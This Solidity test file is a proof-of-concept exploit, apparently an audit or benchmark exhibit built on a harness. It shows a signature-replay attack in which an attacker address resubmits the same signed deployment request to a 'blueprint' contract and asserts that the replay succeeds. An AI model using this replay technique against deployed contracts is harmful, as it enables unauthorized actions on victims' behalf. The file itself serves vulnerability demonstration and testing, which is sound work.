// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_232_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        bytes32 pid = keccak256("replay-project-l01");
        string memory prop = "base64Proposal";
        string memory url = "https://example.com";

        (bytes memory sig, ) = generateSignature(pid, prop, url);

        address attacker = address(0xBAD);
        _attacker(attacker);

        vm.startPrank(attacker);
        blueprint.createProjectIDAndDeploymentRequestWithSig(pid, prop, url, sig);

        bool replayed;
        try blueprint.createProjectIDAndDeploymentRequestWithSig(pid, prop, url, sig) returns (bytes32) {
            replayed = true;
        } catch {
            replayed = false;
        }
        vm.stopPrank();

        assertTrue(replayed, "replay did not succeed");
    }
}
